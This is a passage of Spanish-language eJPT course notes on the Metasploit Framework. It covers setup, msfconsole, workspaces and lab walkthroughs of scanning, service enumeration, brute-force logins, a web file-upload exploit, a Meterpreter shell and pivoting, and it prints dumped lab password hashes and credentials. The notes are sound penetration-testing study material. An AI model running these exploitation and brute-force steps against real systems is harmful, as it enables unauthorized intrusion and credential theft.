---
title: "The Metasploit Framework (MSF)"
aliases: ["Metasploit Framework", "MSF", "eJPT - Metasploit"]
course: eJPT
module: "2. Host & Network Penetration Testing"
type: note
tags: [ine/ejpt/metasploit, tipo/note]
lang: es
---

# The Metasploit Framework (MSF)

> **Navegación:** [Inicio](../../README.md) › [eJPT](../README.md) › [2. Pentesting de Host y Red](README.md)

> [!info] Prerrequisitos
> - Familiaridad básica con Linux y Windows.
> - Familiaridad básica con los protocolos TCP y UDP.

> [!abstract] Objetivos de aprendizaje
> - Comprender, instalar, configurar y utilizar **Metasploit Framework**.
> - Realizar **information gathering**, **enumeration**, **exploitation** y **post-exploitation** con Metasploit.

> [!example] Lista de entrenamiento - Laboratorios PentesterAcademy/INE
> `requiere suscripción`
>
> - [Metasploit Auxiliary modules](https://www.attackdefense.com/listingnoauth?labtype=metasploit&subtype=metasploit-auxiliary)
> - [MITRE ATT&CK Linux Discovery](https://attackdefense.com/listing?labtype=mitre&subtype=mitre-discovery)
> - [Metasploit Meterpreter](https://attackdefense.com/listing?labtype=metasploit&subtype=metasploit-meterpreter)
> - [Linux Vulnerable Servers Exploitation - Metasploit](https://www.attackdefense.com/listingnoauth?labtype=metasploit&subtype=metasploit-linux-exploitation)
> - [Linux Exploitation - Metasploit](https://www.attackdefense.com/listingnoauth?labtype=linux-security-exploitation&subtype=linux-security-exploitation-metasploit)
> - [Linux Post Modules - Metasploit](https://www.attackdefense.com/listingnoauth?labtype=linux-security-post-exploitation&subtype=linux-security-post-exploitation-metasploit)
> - [Win Basic Exploitation - Metasploit](https://www.attackdefense.com/listingnoauth?labtype=windows-exploitation&subtype=windows-exploitation-basics)
> - [Win Pentesting Basic Exploitation](https://attackdefense.com/listing?labtype=windows-exploitation&subtype=windows-exploitation-pentesting)
> - [Win Apps Exploits - Metasploit](https://www.attackdefense.com/listingnoauth?labtype=metasploit&subtype=metasploit-windows-apps-exploits)
> - [Win Post Exploitation - Metasploit](https://www.attackdefense.com/listingnoauth?labtype=windows-post-exploitation&subtype=windows-post-exploitation-metasploit)
> - [Win Maintaining Access](https://attackdefense.com/listing?labtype=windows-maintaining-access&subtype=windows-maintaining-access-basics)

## Introducción a MSF

> [!note]
> [**Metasploit Framework**](https://www.metasploit.com/) (**MSF**) es una plataforma *open-source* de *pentesting* y desarrollo de *exploits*, utilizada para escribir, probar y ejecutar código de explotación.

- Proporciona automatización del ciclo de vida del *penetration testing* (especialmente *exploitation* y *post-exploitation*).
- Se utiliza para desarrollar y probar *exploits*.
- Cuenta con una base de datos mundial de *exploits* públicos y probados.
- Es modular: se pueden añadir e integrar nuevos módulos.
- Viene [preinstalado en Kali Linux](https://www.kali.org/tools/metasploit-framework/).
- Es [*open-source*](https://github.com/rapid7/metasploit-framework).
- Fundado por H.D. Moore en 2003 (desarrollado en Perl), reescrito en Ruby en 2007, adquirido por [Rapid7](https://www.rapid7.com/) en 2009 y lanzado como Metasploit v6.0 en 2020.
- **Metasploit Framework** es la edición comunitaria (*Community Edition*).
- Metasploit Pro y Express son las versiones comerciales.

> [!tip]
> Consulta el curso gratuito [Metasploit Unleashed – Free Ethical Hacking Course by OffSec](https://www.offsec.com/metasploit-unleashed/).

### Terminología

| Término | Descripción |
| --- | --- |
| **Interface** | Métodos para interactuar con Metasploit Framework (`msfconsole`, Metasploit cmd) |
| **Module** | Fragmentos de código que realizan una tarea específica (por ejemplo, un *exploit*) |
| **Vulnerability** | Fallo o debilidad explotable en un sistema informático o red |
| **Exploit** | Código o módulo utilizado para aprovechar una vulnerabilidad |
| **Payload** | Fragmento de código entregado al objetivo mediante un *exploit* (ejecuta comandos arbitrarios o proporciona acceso remoto) |
| **Listener** | Utilidad que escucha una conexión entrante procedente de un objetivo |

> [!tip]
> Se lanza el **Exploit** (aprovecha la vulnerabilidad) ➡️ se despliega el **Payload** (ejecuta un comando de *reverse shell*) ➡️ se conecta de vuelta al **Listener**.

### Interfaces

> [!note]
> **Metasploit Framework Console** (**[MSFconsole](https://www.offsec.com/metasploit-unleashed/msfconsole/)**) — interfaz todo en uno que proporciona acceso a todas las funcionalidades de MSF.

![msfconsole](assets/image-20230409121754103.png)

> [!note]
> **Metasploit Framework Command Line Interface** (**[MSFcli](https://www.offsec.com/metasploit-unleashed/msfcli/)**) — utilidad de línea de comandos usada para facilitar la creación de *scripts* de automatización que emplean módulos de Metasploit.

- Descontinuada en 2015; `msfconsole` puede utilizarse con la misma funcionalidad de *redirigir la salida de otras herramientas hacia `msfcli` y viceversa*.

> [!note]
> **Metasploit Community Edition GUI** — interfaz gráfica web (*front-end* GUI) para MSF.

> [!note]
> [**Armitage**](https://www.kali.org/tools/armitage/) — herramienta gratuita de gestión de ciberataques con interfaz gráfica basada en Java para MSF.

- Visualiza objetivos y simplifica el descubrimiento de red.
- Recomienda *exploits*.
- Expone las capacidades avanzadas de MSF.

### [Arquitectura](https://www.offsec.com/metasploit-unleashed/metasploit-architecture/)

![Arquitectura de Metasploit Framework - oreilly.com](assets/16c68136-bdbb-4846-be83-4e93822ee0de.png)

> [!note]
> Un **módulo** (*module*) es el fragmento de código que puede utilizarse y ejecutarse mediante MSF.

Las **librerías** de MSF (Rex, Core, Base) permiten extender e iniciar funcionalidades, facilitando la ejecución de módulos sin necesidad de escribir código adicional.

### [Módulos](https://www.offsec.com/metasploit-unleashed/modules-and-locations/)

| Módulo MSF | Descripción |
| --- | --- |
| **Exploit** | Se utiliza para aprovechar una vulnerabilidad; suele ir acompañado de un *payload* |
| **Payload** | Código entregado y ejecutado de forma remota en el objetivo *tras una explotación exitosa* — **ej.:** una *reverse shell* que inicia una conexión |
| **Encoder** | Se utiliza para codificar *payloads* con el fin de evadir la detección de antivirus — **ej.:** esquema de codificación [shikata_ga_nai](https://www.mandiant.com/resources/blog/shikata-ga-nai-encoder-still-going-strong) |
| **NOPS** | Mantienen consistente el tamaño de los *payloads* entre intentos de explotación y garantizan la *estabilidad del payload* en el sistema objetivo |
| **Auxiliary** | No se empareja con un *payload*; se utiliza para ejecutar funcionalidades adicionales — **ej.:** *port scanners*, *fuzzers*, *sniffers*, etc. |

### [Tipos de Payload](https://www.offsec.com/metasploit-unleashed/payloads/)

Los **payloads** se crean en tiempo de ejecución a partir de distintos componentes. Según el sistema objetivo y la infraestructura, existen dos tipos de *payloads* que se pueden emplear:

- **Non-Staged Payload** — se envía al sistema objetivo tal cual, junto con el *exploit*.
- **Staged Payload** — se envía al objetivo en dos partes:
  - El **stager** (primera parte) establece un canal de comunicación estable entre el atacante y el objetivo. Contiene un *payload* (el *stage*) que inicia una conexión inversa de vuelta hacia el atacante.
  - El **stage** (segunda parte) es descargado por el *stager* y ejecutado:
    - Ejecuta comandos arbitrarios en el objetivo.
    - Proporciona una *reverse shell* o una sesión de Meterpreter.

> [!note]
> [**Meterpreter**](https://www.offsec.com/metasploit-unleashed/about-meterpreter/) es un *payload* multifuncional avanzado que se ejecuta mediante *stagers* de *DLL injection* en memoria sobre el sistema objetivo.

- Se comunica a través del *socket* del *stager*.
- Proporciona un intérprete de comandos interactivo en el sistema objetivo.

### [Sistema de archivos](https://www.offsec.com/metasploit-unleashed/filesystem-and-libraries/)

```bash
ls /usr/share/metasploit-framework
```

![ls /usr/share/metasploit-framework](assets/image-20230409193231022.png)

- El sistema de archivos de MSF es intuitivo y está organizado por directorios.
- Los módulos se almacenan en:
  - `/usr/share/metasploit-framework/modules/`
  - `~/.msf4/modules` — módulos definidos por el usuario

![](assets/image-20230409193537174.png)

![](assets/image-20230409194316207.png)

![](assets/image-20230409194335838.png)

***

### Pentesting con MSF

> [!note]
> [**PTES**](http://www.pentest-standard.org/index.php/Main_Page) (**P**enetration **T**esting **E**xecution **S**tandard) es una metodología compuesta por 7 secciones principales, definidas por el estándar como una base integral para la ejecución de pruebas de penetración.

- Puede adoptarse como hoja de ruta para integrar Metasploit y comprender las fases de un *penetration test*.

> [!info] Fases típicas de un pentest
> **Pre-Engagement Interactions**
>
> ⬇️
>
> **Information Gathering**
>
> ⬇️
>
> **Enumeration**
> - Threat Modeling
> - Vulnerability Analysis
>
> ⬇️
>
> **Exploitation**
> - Identificar servicios vulnerables
> - Preparar código de explotación
> - Obtener acceso (*Gaining Access*)
> - Evadir detección de AV (*Bypass AV detection*)
> - Pivoting
>
> ⬇️
>
> **Post Exploitation**
> - Privilege Escalation
> - Mantener acceso persistente (*Maintaining Persistent Access*)
> - Borrado de huellas (*Clearing Tracks*)
>
> ⬇️
>
> **Reporting**

| Fase de Pentesting | Implementación en MSF |
| :---: | --- |
| **Information Gathering & Enumeration** | Módulos Auxiliary, reportes de `nmap` |
| **Vulnerability Scanning** | Módulos Auxiliary, reportes de `nessus` |
| **Exploitation** | Módulos Exploit y Payloads |
| **Post Exploitation** | Meterpreter |
| **Privilege Escalation** | Módulos de Post Exploitation, Meterpreter |
| **Maintaining Persistent Access** | Módulos de Post Exploitation, Persistence |

![Metodología PTES - infopulse.com](assets/ptes-methodology-pic-1-infopulse.png)

## Fundamentos de Metasploit

### [Base de datos](https://www.offsec.com/metasploit-unleashed/using-databases/)

> [!note]
> La **Metasploit Framework Database** (**msfdb**) contiene todos los datos utilizados con MSF, como evaluaciones, resultados de escaneos, etc.

- Utiliza PostgreSQL como base de datos principal — el servicio `postgresql` debe estar en ejecución.
- Facilita la importación y el almacenamiento de resultados de escaneos (procedentes de Nmap, Nessus y otras herramientas).

### [Configuración de MSF en Kali](https://www.kali.org/docs/tools/starting-metasploit-framework-in-kali/)

- Usa el gestor de paquetes APT en Kali Linux (o en distribuciones basadas en Debian):

```bash
sudo apt update && sudo apt install metasploit-framework -y
```

- Habilita `postgresql` en el arranque, inicia el servicio e inicializa la base de datos de MSF:

```bash
sudo systemctl enable postgresql
sudo systemctl restart postgresql
sudo msfdb init
```

- Ejecuta **`msfconsole`** para iniciar la Metasploit Framework Console:

```bash
msfconsole
```

- Comprueba que la conexión a la base de datos esté activa dentro de `msfconsole`:

```bash
db_status
```

> [!tip]
> Consulta este artículo de StationX ➡️ [How to Use Metasploit in Kali Linux + Metasploitable3](https://www.stationx.net/how-to-use-metasploit-in-kali-linux/), que cubre:
> - Despliegue de una máquina virtual Kali Linux con Metasploit preinstalado.
> - Configuración de un objetivo en laboratorio virtual, Metasploitable3, con Vagrant.
> - Un recorrido práctico contra un servidor MySQL vulnerable.
> - Preguntas frecuentes (FAQ).

### [MSFConsole](https://www.offsec.com/metasploit-unleashed/msfconsole/)

> [!note]
> **Metasploit Framework Console** (**msfconsole**) es una interfaz todo en uno y una consola centralizada que da acceso a todas las opciones y funciones de MSF.

- Se inicia ejecutando el comando `msfconsole`:

```bash
msfconsole
```

- Ejecútala en modo silencioso (*quiet mode*) sin el banner con:

```bash
msfconsole -q
```

### Variables de módulo

Un módulo de MSF requiere información adicional que se configura mediante **variables** de MSF, tanto *locales* como *globales*, denominadas **`options`** dentro de `msfconsole`.

**Ejemplos de variables** (dependen del módulo seleccionado):

- `LHOST` — dirección IP del atacante
- `LPORT` — número de puerto del atacante (para recibir la conexión inversa)
- `RHOST` — dirección IP del objetivo
- `RHOSTS` — direcciones IP de múltiples objetivos o redes
- `RPORT` — número de puerto del objetivo

### Comandos útiles

- Ejecuta `msfconsole` y revisa estos comandos útiles:

```bash
help
version

show -h
show all
show exploits

search <STRING>
use <MODULE_NAME>
set <OPTION>
run
execute # same as run

sessions
connect
```

![](assets/image-20230412141325709.png)

![](assets/image-20230412141308687.png)

#### Ejemplo de Port Scan

```bash
search portscan
use auxiliary/scanner/portscan/tcp
show options
set RHOSTS <TARGET_IP>
set PORTS 1-1000
run
# CTRL+C to cancel the running process
back
```

![](assets/image-20230412175031929.png)

#### Ejemplo de Exploits por CVE

```bash
search cve:2017 type:exploit platform:windows
```

![search cve:2017 type:exploit platform:window](assets/image-20230412175150747.png)

#### Ejemplo de opciones de Payload

```bash
search eternalblue
use 0
# specify the identifier
set payload <PAYLOAD_NAME>
set RHOSTS <TARGET_IP>
run
# or
exploit
```

![](assets/image-20230412175427698.png)

![](assets/image-20230412175734432.png)

### [Workspaces](https://docs.rapid7.com/metasploit/managing-workspaces/)

> [!note]
> Los **Workspaces** de Metasploit permiten gestionar y organizar los *hosts*, datos, escaneos y actividades almacenados en `msfdb`.

- Importar, manipular y exportar datos.
- Crear, gestionar y alternar entre *workspaces*.
- Ordenar y organizar las evaluaciones del *penetration test*.

> [!tip]
> *Se recomienda crear un nuevo workspace para cada auditoría o proyecto (engagement).*

```bash
msfconsole -q
db_status
	[*] Connected to msf. Connection type: postgresql.
```

```bash
workspace -h
```

![workspace -h](assets/image-20230412183240012.png)

```bash
workspace
# current working workspace
	* default
```

- **Crear** un nuevo *workspace*:

```bash
workspace -a Test
```

![](assets/image-20230412183002282.png)

- **Cambiar** de *workspace*:

```bash
workspace <WORKSPACE_NAME>
```

```bash
workspace -a INE
```

- **Eliminar** un *workspace*:

```bash
workspace -d Test
```

## Information Gathering & Enumeration con MSF

- Metasploit Framework permite importar resultados de `nmap`.

### Enumeración con Nmap

Los resultados de enumeración de **`nmap`** (*versiones de servicios, sistemas operativos, etc.*) pueden exportarse a un archivo que luego se importa en MSF para continuar con la detección y la explotación.

> [!example]
> Consulta el laboratorio completo de *information gathering* con `nmap` en [este laboratorio de Nmap Host Discovery](../assessment-methodologies/1-info-gathering.md#laboratorio-con-nmap) (al final de la página).

Algunos comandos:

```bash
nmap <TARGET_IP>
nmap -Pn <TARGET_IP>
nmap -Pn -sV -O <TARGET_IP>
```

- Exporta los resultados del escaneo de `nmap` en un archivo con formato **`.XML`** que pueda importarse en MSF:

```bash
nmap -Pn -sV -O 10.2.18.161 -oX windows_server_2012
```

### [Importación a MSFdb](https://www.offsec.com/metasploit-unleashed/using-databases/)

- En el mismo entorno de laboratorio anterior, utiliza `msfconsole` para importar los resultados en MSF mediante el comando `db_import`:

```bash
service postgresql start
msfconsole
```

- Dentro de `msfconsole`:

```bash
db_status
workspace -a Win2k12
```

```bash
db_import /root/windows_server_2012
```

```bash
[*] Importing 'Nmap XML' data
[*] Import: Parsing with 'Nokogiri v1.10.7'
[*] Importing host 10.2.18.161
[*] Successfully imported /root/windows_server_2012
```

```bash
hosts
services
vulns
loot
creds
notes
```

![](assets/image-20230412190333138.png)

- Ejecuta un escaneo con `nmap` *desde la propia consola de MSF e importa los resultados en un workspace dedicado*:

```bash
workspace -a nmap_MSF
```

```bash
db_nmap -Pn -sV -O <TARGET_IP>
```

![](assets/image-20230412190726940.png)

### [Port Scanning](https://www.offsec.com/metasploit-unleashed/port-scanning/)

Los **módulos Auxiliary** de MSF se emplean durante las fases de *information gathering* (de forma similar a `nmap`) y *post-exploitation* del *pentest*:

- Realizar escaneo de puertos TCP/UDP.
- Enumerar servicios.
- Descubrir *hosts* en distintas subredes (fase de *post-exploitation*).

#### Laboratorio: Network Service Scanning

> [!example] Laboratorio
> [T1046 : Network Service Scanning](https://attackdefense.com/challengedetails?cid=1869)

```bash
service postgresql start && msfconsole -q
```

```bash
workspace -a Port_scan
search portscan
use auxiliary/scanner/portscan/tcp
set RHOSTS 192.41.167.3
run
```

![](assets/image-20230412220747788.png)

```bash
curl 192.41.167.3
```

- Explotación:

```bash
search xoda
use exploit/unix/webapp/xoda_file_upload
set RHOSTS 192.41.167.3
set TARGETURI /
run
```

![](assets/image-20230412221111369.png)

- Realiza un escaneo de red sobre el segundo objetivo:

```bash
meterpreter > shell
```

```bash
/bin/bash -i
ifconfig
# 192.26.158.2 Local Lan subnet IP
exit
```

- Añade la ruta dentro de `meterpreter` y envía la sesión de Meterpreter a segundo plano (*background*):

```bash
run autoroute -s 192.26.158.2
background
```

![](assets/image-20230412221528898.png)

```bash
search portscan
use auxiliary/scanner/portscan/tcp
set RHOSTS 192.26.158.3
run
```

```bash
# the port scan will be performed through the first target system using the route
[+] 192.26.158.3: - 192.26.158.3:22 - TCP OPEN
[+] 192.26.158.3: - 192.26.158.3:21 - TCP OPEN
[+] 192.26.158.3: - 192.26.158.3:80 - TCP OPEN
```

- Sube y ejecuta `nmap` contra el segundo objetivo desde la primera máquina comprometida:

```bash
sessions 1
upload /root/tools/static-binaries/nmap /tmp/nmap
shell
```

```bash
/bin/bash -i
cd /tmp
chmod +x ./nmap
./nmap -p- 192.26.158.3
```

```bash
21/tcp open  ftp
22/tcp open  ssh
80/tcp open  http
```

> [!tip]
> Hay **`3`** servicios en ejecución en la segunda máquina objetivo.

#### Escaneo UDP

- Dentro de `msfconsole`:

```bash
search udp_sweep
use auxiliary/scanner/discovery/udp_sweep
set RHOSTS 192.41.167.3
run
```

### [Enumeración de servicios](https://www.offsec.com/metasploit-unleashed/service-identification/)

> [!example]
> Consulta los [laboratorios de la sección de Enumeration aquí](../assessment-methodologies/3-enumeration.md) para ver la enumeración básica con `nmap`.

A continuación se presentan algunos comandos y módulos de MSF para la **enumeración de servicios** en los mismos laboratorios de la sección de Enumeration.

- Los módulos *auxiliary* pueden utilizarse para enumeración, ataques de *brute-force*, etc.

> [!important]
> **En cada máquina atacante, ejecuta este comando para iniciar `msfconsole`:**

```bash
service postgresql start && msfconsole -q
```

- Configura una **variable global**. Esto establecerá la opción `RHOSTS` para todos los módulos que utilices:

```bash
setg RHOSTS <TARGET_IP>
```

#### [FTP](../assessment-methodologies/3-enumeration/ftp-enum.md)

> **`auxiliary/scanner/ftp/ftp_version`**

```bash
ip -br -c a
workspace -a FTP_ENUM
search portscan
use auxiliary/scanner/portscan/tcp
set RHOSTS 192.146.175.3
run
```

```bash
[+] 192.146.175.3: - 192.146.175.3:21 - TCP OPEN
```

```bash
back
search type:auxiliary name:ftp
use auxiliary/scanner/ftp/ftp_version
set RHOSTS 192.146.175.3
run
```

```bash
[+] 192.146.175.3:21 - FTP Banner: '220 ProFTPD 1.3.5a Server (AttackDefense-FTP) [::ffff:192.146.175.3]\x0d\x0a'

search ProFTPD
```

> **`auxiliary/scanner/ftp/ftp_login`**

```bash
back
search type:auxiliary name:ftp
use auxiliary/scanner/ftp/ftp_login
show options
set RHOSTS 192.146.175.3
set USER_FILE /usr/share/metasploit-framework/data/wordlists/common_users.txt
set PASS_FILE /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt
run
```

```bash
[+] 192.146.175.3:21 - 192.146.175.3:21 - Login Successful: sysadmin:654321
```

> **`auxiliary/scanner/ftp/anonymous`**

```bash
back
search type:auxiliary name:ftp
use auxiliary/scanner/ftp/anonymous
set RHOSTS 192.146.175.3
run
```

#### [SMB/SAMBA](../assessment-methodologies/3-enumeration/smb-enum.md#lab-3)

> **`auxiliary/scanner/smb/smb_version`**

```bash
ip -br -c a
setg RHOSTS 192.132.155.3
workspace -a SMB_ENUM
search type:auxiliary name:smb
use auxiliary/scanner/smb/smb_version
options
run
```

```bash
[*] 192.132.155.3:445 - Host could not be identified: Windows 6.1 (Samba 4.3.11-Ubuntu)
```

> **`auxiliary/scanner/smb/smb_enumusers`**

```bash
back
search type:auxiliary name:smb
use auxiliary/scanner/smb/smb_enumusers
info
run
```

```bash
[+] 192.132.155.3:139 - SAMBA-RECON [ john, elie, aisha, shawn, emma, admin ] ( LockoutTries=0 PasswordMin=5 )
```

> **`auxiliary/scanner/smb/smb_enumshares`**

```bash
back
search type:auxiliary name:smb
use auxiliary/scanner/smb/smb_enumshares
set ShowFiles true
run
```

```bash
[+] 192.132.155.3:139 - public - (DS) 
[+] 192.132.155.3:139 - john - (DS) 
[+] 192.132.155.3:139 - aisha - (DS) 
[+] 192.132.155.3:139 - emma - (DS) 
[+] 192.132.155.3:139 - everyone - (DS) 
[+] 192.132.155.3:139 - IPC$ - (I) IPC Service (samba.recon.lab)
```

> [**`auxiliary/scanner/smb/smb_login`**](https://www.offsec.com/metasploit-unleashed/smb-login-check/)

```bash
back
search smb_login
use auxiliary/scanner/smb/smb_login
options
set SMBUser admin
set PASS_FILE /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt
run
```

```bash
[+] 192.132.155.3:445 - 192.132.155.3:445 - Success: '.\admin:password'
```

#### [HTTP](../assessment-methodologies/3-enumeration/http-enum.md#laboratorio-3)

> [!example] Laboratorio
> [Metasploit - Apache Enumeration Lab](https://www.attackdefense.com/challengedetails?cid=118)

- Recuerda especificar el puerto correcto en las opciones y, si el objetivo es un servidor web con SSL habilitado, indicarlo también.

```bash
ip -br -c a
setg RHOSTS 192.106.226.3
setg RHOST 192.106.226.3
workspace -a HTTP_ENUM
```

> **`auxiliary/scanner/http/apache_userdir_enum`**

```bash
search apache_userdir_enum
use auxiliary/scanner/http/apache_userdir_enum
options
info
set USER_FILE /usr/share/metasploit-framework/data/wordlists/common_users.txt
run
```

```bash
[+] http://192.106.226.3/ - Users found: rooty
```

> **`auxiliary/scanner/http/brute_dirs`**

> **`auxiliary/scanner/http/dir_scanner`**

```bash
search dir_scanner
use auxiliary/scanner/http/dir_scanner
options
run
```

> **`auxiliary/scanner/http/dir_listing`**

> **`auxiliary/scanner/http/http_put`**

```bash
[+] Found http://192.106.226.3:80/cgi-bin/ 404 (192.106.226.3)
[+] Found http://192.106.226.3:80/data/ 404 (192.106.226.3)
[+] Found http://192.106.226.3:80/doc/ 404 (192.106.226.3)
[+] Found http://192.106.226.3:80/downloads/ 404 (192.106.226.3)
[+] Found http://192.106.226.3:80/icons/ 404 (192.106.226.3)
[+] Found http://192.106.226.3:80/manual/ 404 (192.106.226.3)
[+] Found http://192.106.226.3:80/secure/ 404 (192.106.226.3)
[+] Found http://192.106.226.3:80/users/ 404 (192.106.226.3)
[+] Found http://192.106.226.3:80/uploads/ 404 (192.106.226.3)
[+] Found http://192.106.226.3:80/web_app/ 404 (192.106.226.3)
[+] Found http://192.106.226.3:80/view/ 404 (192.106.226.3)
[+] Found http://192.106.226.3:80/webadmin/ 404 (192.106.226.3)
[+] Found http://192.106.226.3:80/webmail/ 404 (192.106.226.3)
[+] Found http://192.106.226.3:80/webdb/ 404 (192.106.226.3)
[+] Found http://192.106.226.3:80/webdav/ 404 (192.106.226.3)
[+] Found http://192.106.226.3:80/~admin/ 404 (192.106.226.3)
[+] Found http://192.106.226.3:80/~nobody/ 404 (192.106.226.3)
```

> **`auxiliary/scanner/http/files_dir`**

```bash
search files_dir
use auxiliary/scanner/http/files_dir
options
set DICTIONARY /usr/share/metasploit-framework/data/wmap/wmap_files.txt
run
```

```bash
[+] Found http://192.106.226.3:80/file.backup 200
[*] Using code '404' as not found for files with extension .bak
[*] Using code '404' as not found for files with extension .c
[+] Found http://192.106.226.3:80/code.c 200
[*] Using code '404' as not found for files with extension .cfg
[+] Found http://192.106.226.3:80/code.cfg 200
[*] Using code '404' as not found for files with extension .class
[...]
[*] Using code '404' as not found for files with extension .html
[+] Found http://192.106.226.3:80/index.html 200
[*] Using code '404' as not found for files with extension .htm
[...]
[+] Found http://192.106.226.3:80/test.php 200
[*] Using code '404' as not found for files with extension .tar
[...]
```

> **`auxiliary/scanner/http/http_login`**

```bash
search http_login
use auxiliary/scanner/http/http_login
options
set AUTH_URI /secure/
unset USERPASS_FILE
echo "rooty" > user.txt
set USER_FILE /root/user.txt
set PASS_FILE /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt
set VERBOSE false
run
```

> **`auxiliary/scanner/http/http_header`**

```bash
search http_header
use auxiliary/scanner/http/http_header
options
run
```

```bash
[+] 192.106.226.3:80 : CONTENT-TYPE: text/html
[+] 192.106.226.3:80 : LAST-MODIFIED: Wed, 27 Feb 2019 04:21:01 GMT
[+] 192.106.226.3:80 : SERVER: Apache/2.4.18 (Ubuntu)
[+] 192.106.226.3:80 : detected 3 headers
```

> **`auxiliary/scanner/http/http_version`**

```bash
search type:auxiliary name:http
use auxiliary/scanner/http/http_version
options
run
# in case of HTTPS website, set RPORT=443 and SSL="true"
```

```bash
[+] 192.106.226.3:80 Apache/2.4.18 (Ubuntu)
```

> **`auxiliary/scanner/http/robots_txt`**

```bash
search robots_txt
use auxiliary/scanner/http/robots_txt
options
run
```

```bash
[+] Contents of Robots.txt:
# robots.txt for attackdefense 
User-agent: test                     
# Directories
Allow: /webmail
User-agent: *
# Directories
Disallow: /data
Disallow: /secure
```

```bash
curl http://192.106.226.3/data/
curl http://192.106.226.3/secure/
```

#### [MYSQL](../assessment-methodologies/3-enumeration/mysql-enum.md)

> [!example] Laboratorio
> [Metasploit - MySQL Enumeration Lab](https://www.attackdefense.com/challengedetails?cid=120)

```bash
ip -br -c a
setg RHOSTS 192.64.22.3
setg RHOST 192.64.22.3
workspace -a MYSQL_ENUM
```

> **`auxiliary/admin/mysql/mysql_enum`**

```bash
search mysql_enum
use auxiliary/admin/mysql/mysql_enum
info
set USERNAME root
set PASSWORD twinkle
run
```

```bash
[*] 192.64.22.3:3306 - Running MySQL Enumerator...
[*] 192.64.22.3:3306 - Enumerating Parameters
[*] 192.64.22.3:3306 -  MySQL Version: 5.5.61-0ubuntu0.14.04.1
[*] 192.64.22.3:3306 -  Compiled for the following OS: debian-linux-gnu
[*] 192.64.22.3:3306 -  Architecture: x86_64
[*] 192.64.22.3:3306 -  Server Hostname: victim-1
[*] 192.64.22.3:3306 -  Data Directory: /var/lib/mysql/
[*] 192.64.22.3:3306 -  Logging of queries and logins: OFF
[*] 192.64.22.3:3306 -  Old Password Hashing Algorithm OFF
[*] 192.64.22.3:3306 -  Loading of local files: ON
[*] 192.64.22.3:3306 -  Deny logins with old Pre-4.1 Passwords: OFF
[*] 192.64.22.3:3306 -  Allow Use of symlinks for Database Files: YES
[*] 192.64.22.3:3306 -  Allow Table Merge: 
[*] 192.64.22.3:3306 -  SSL Connection: DISABLED
[*] 192.64.22.3:3306 - Enumerating Accounts:
[*] 192.64.22.3:3306 -  List of Accounts with Password Hashes:
[+] 192.64.22.3:3306 -          User: root Host: localhost Password Hash: *A0E23B565BACCE3E70D223915ABF2554B2540144
[+] 192.64.22.3:3306 -          User: root Host: 891b50fafb0f Password Hash: 
[+] 192.64.22.3:3306 -          User: root Host: 127.0.0.1 Password Hash: 
[+] 192.64.22.3:3306 -          User: root Host: ::1 Password Hash: 
[+] 192.64.22.3:3306 -          User: debian-sys-maint Host: localhost Password Hash: *F4E71A0BE028B3688230B992EEAC70BC598FA723
[+] 192.64.22.3:3306 -          User: root Host: % Password Hash: *A0E23B565BACCE3E70D223915ABF2554B2540144
[+] 192.64.22.3:3306 -          User: filetest Host: % Password Hash: *81F5E21E35407D884A6CD4A731AEBFB6AF209E1B
[+] 192.64.22.3:3306 -          User: ultra Host: localhost Password Hash: *94BDCEBE19083CE2A1F959FD02F964C7AF4CFC29
[+] 192.64.22.3:3306 -          User: guest Host: localhost Password Hash: *17FD2DDCC01E0E66405FB1BA16F033188D18F646
[+] 192.64.22.3:3306 -          User: gopher Host: localhost Password Hash: *027ADC92DD1A83351C64ABCD8BD4BA16EEDA0AB0
[+] 192.64.22.3:3306 -          User: backup Host: localhost Password Hash: *E6DEAD2645D88071D28F004A209691AC60A72AC9
[+] 192.64.22.3:3306 -          User: sysadmin Host: localhost Password Hash: *78A1258090DAA81738418E11B73EB494596DFDD3
[*] 192.64.22.3:3306 -  The following users have GRANT Privilege:
[...]
```

> **`auxiliary/admin/mysql/mysql_sql`**

```bash
search mysql_sql
use auxiliary/admin/mysql/mysql_sql
options
set USERNAME root
set PASSWORD twinkle
run
# set an SQL query
set SQL show databases;
run
```

```bash
[*] 192.64.22.3:3306 - Sending statement: 'select version()'...
[*] 192.64.22.3:3306 -  | 5.5.61-0ubuntu0.14.04.1 |

[*] 192.64.22.3:3306 - Sending statement: 'show databases;'...
[*] 192.64.22.3:3306 -  | information_schema |
[*] 192.64.22.3:3306 -  | mysql |
[*] 192.64.22.3:3306 -  | performance_schema |
[*] 192.64.22.3:3306 -  | upload |
[*] 192.64.22.3:3306 -  | vendors |
[*] 192.64.22.3:3306 -  | videos |
[*] 192.64.22.3:3306 -  | warehouse |
```

> **`auxiliary/scanner/mysql/mysql_file_enum`**

> **`auxiliary/scanner/mysql/mysql_hashdump`**

> **`auxiliary/scanner/mysql/mysql_login`**

```bash
search mysql_login
use auxiliary/scanner/mysql/mysql_login
options
set USERNAME root
set PASS_FILE /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt
set VERBOSE false
set STOP_ON_SUCCESS false
run
```

```bash
[+] 192.64.22.3:3306 - 192.64.22.3:3306 - Success: 'root:twinkle'
```

> **`auxiliary/scanner/mysql/mysql_schemadump`**

```bash
search mysql_schemadump
use auxiliary/scanner/mysql/mysql_schemadump
options
set USERNAME root
set PASSWORD twinkle
run
```

```bash
[+] 192.64.22.3:3306 - Schema stored in:
/root/.msf4/loot/20230413112948_MYSQL_ENUM_192.64.22.3_mysql_schema_807923.txt
[+] 192.64.22.3:3306 - MySQL Server Schema
 Host: 192.64.22.3
 Port: 3306
 ====================
---
- DBName: upload
  Tables: []
- DBName: vendors
  Tables: []
- DBName: videos
  Tables: []
- DBName: warehouse
  Tables: []
```

> **`auxiliary/scanner/mysql/mysql_version`**

```bash
search type:auxiliary name:mysql
use auxiliary/scanner/mysql/mysql_version
options
run
```

```bash
[+] 192.64.22.3:3306 - 192.64.22.3:3306 is running MySQL 5.5.61-0ubuntu0.14.04.1 (protocol 10)
# MySQL and Ubuntu versions enumerated!
```

> **`auxiliary/scanner/mysql/mysql_writable_dirs`**

- Comprueba los datos enumerados de MySQL dentro de MSF:

```bash
hosts
services
loot
creds
```

![](assets/image-20230413133324466.png)

#### [SSH](../assessment-methodologies/3-enumeration/ssh-enum.md)

> [!example] Laboratorio
> [Metasploit - SSH Login](https://attackdefense.com/challengedetails?cid=1526)

```bash
ip -br -c a
setg RHOSTS 192.127.196.3
setg RHOST 192.127.196.3
workspace -a SSH_ENUM
```

> **`auxiliary/scanner/ssh/ssh_version`**

```bash
